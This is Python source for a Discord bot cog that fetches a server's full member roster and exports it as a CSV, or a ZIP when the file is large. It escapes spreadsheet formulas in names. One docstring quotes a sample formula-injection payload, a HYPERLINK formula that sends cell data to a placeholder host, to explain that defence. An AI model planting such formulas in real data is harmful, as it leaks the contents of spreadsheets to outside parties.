"""Resolve a current roster and encode an upload-sized CSV or ZIP."""

from __future__ import annotations

import asyncio
import csv
from collections.abc import Iterable, Sequence
from dataclasses import dataclass
from io import BytesIO, StringIO
from typing import Any
from zipfile import ZIP_DEFLATED, ZipFile

import discord
from redbot.core import commands

MEMBER_EXPORT_TIMEOUT_SECONDS = 120
MIN_DRIFT_TOLERANCE_GUILD_SIZE = 5
MAX_MEMBER_COUNT_DRIFT_DENOMINATOR = 100



async def resolve_guild_members(
    guild: discord.Guild,
) -> tuple[tuple[discord.Member, ...] | None, str | None]:
    chunked_members = None
    if (
        not getattr(guild, "unavailable", False)
        and not bool(guild.chunked)
        and callable(getattr(guild, "chunk", None))
    ):
        try:
            chunked_members = await asyncio.wait_for(
                guild.chunk(cache=True),
                timeout=MEMBER_EXPORT_TIMEOUT_SECONDS,
            )
        except asyncio.TimeoutError as error:
            raise commands.UserFeedbackCheckFailure(
                "Fetching the member list timed out. Try again later"
            ) from error
    members = complete_guild_members(guild, chunked_members)
    if members is None:
        return None, describe_incomplete_member_cache(guild, chunked_members)
    return members, None

def member_count_within_drift(actual_count: int, reported_count: int) -> bool:
    """Allow small member_count drift while rejecting truncated member lists."""
    if reported_count <= 0 or actual_count >= reported_count:
        return True
    if reported_count < MIN_DRIFT_TOLERANCE_GUILD_SIZE:
        return False
    allowed_deficit = max(1, reported_count // MAX_MEMBER_COUNT_DRIFT_DENOMINATOR)
    return reported_count - actual_count <= allowed_deficit


def complete_guild_members(
    guild: Any,
    chunked_members: Any = None,
) -> tuple[Any, ...] | None:
    """Return a complete member tuple from a completed chunk or full cache, or None."""
    has_member_count = hasattr(guild, "member_count")
    reported_count = getattr(guild, "member_count", None)
    if getattr(guild, "unavailable", False) or (
        has_member_count and reported_count is None
    ):
        return None
    if isinstance(chunked_members, (list, tuple)):
        deduped = tuple({int(member.id): member for member in chunked_members}.values())
        if reported_count is not None and not member_count_within_drift(
            len(deduped), reported_count
        ):
            return None
        return deduped
    members = tuple(getattr(guild, "members", ()))
    if not bool(getattr(guild, "chunked", False)) or (
        has_member_count and len(members) != reported_count
    ):
        return None
    return members


def describe_incomplete_member_cache(
    guild: Any,
    chunked_members: Any = None,
    *,
    source_label: str = "Discord chunk",
) -> str:
    """Explain why a guild's member cache or chunk result is incomplete."""
    if getattr(guild, "unavailable", False):
        return "Discord reports this server as unavailable"
    has_member_count = hasattr(guild, "member_count")
    reported_count = getattr(guild, "member_count", None)
    if has_member_count and reported_count is None:
        return "Discord did not report the server member count"
    if isinstance(chunked_members, (list, tuple)):
        actual = len({int(member.id): member for member in chunked_members})
        if reported_count is not None:
            return (
                f"{source_label} returned {actual:,} members "
                f"while reporting {reported_count:,}"
            )
        return f"{source_label} returned {actual:,} members"
    cached = len(getattr(guild, "members", ()))
    chunked = "yes" if bool(getattr(guild, "chunked", False)) else "no"
    if reported_count is not None:
        return (
            f"Discord member cache has {cached:,}/{reported_count:,} members "
            f"(chunked: {chunked})"
        )
    return f"Discord member cache has {cached:,} members (chunked: {chunked})"


class ExportTooLarge(RuntimeError):
    def __init__(self, csv_size: int, zip_size: int, upload_limit: int) -> None:
        super().__init__("Export is too large to upload")
        self.csv_size = csv_size
        self.zip_size = zip_size
        self.upload_limit = upload_limit


@dataclass(frozen=True, slots=True)
class ExportPayload:
    filename: str
    data: bytes


_FORMULA_PREFIXES = ("=", "+", "-", "@", "\t", "\r")


def _neutralize_formula(value: str) -> str:
    """Stop spreadsheets from evaluating a Discord name as a formula.

    Usernames and display names are attacker-controlled, so a name such as
    ``=HYPERLINK("http://example.invalid/"&A1,"x")`` would execute when the
    export is opened in Excel or LibreOffice. Prefixing with an apostrophe
    keeps the cell text intact while forcing it to be read as a literal.
    """
    if value.startswith(_FORMULA_PREFIXES):
        return f"'{value}"
    return value


def _build_csv(
    headers: Sequence[str],
    rows: Iterable[Sequence[object]],
) -> bytes:
    output = StringIO(newline="")
    writer = csv.writer(output, lineterminator="\n")
    writer.writerow(headers)
    writer.writerows(
        tuple(
            _neutralize_formula(value) if isinstance(value, str) else value
            for value in row
        )
        for row in rows
    )
    return output.getvalue().encode("utf-8")


def build_csv_export(
    headers: Sequence[str],
    rows: Iterable[Sequence[object]],
    upload_limit: int,
    stem: str,
) -> ExportPayload:
    csv_data = _build_csv(headers, rows)
    if len(csv_data) <= upload_limit:
        return ExportPayload(f"{stem}.csv", csv_data)
    buffer = BytesIO()
    with ZipFile(buffer, "w", compression=ZIP_DEFLATED) as archive:
        archive.writestr(f"{stem}.csv", csv_data)
    zip_data = buffer.getvalue()
    if len(zip_data) > upload_limit:
        raise ExportTooLarge(len(csv_data), len(zip_data), upload_limit)
    return ExportPayload(f"{stem}.zip", zip_data)
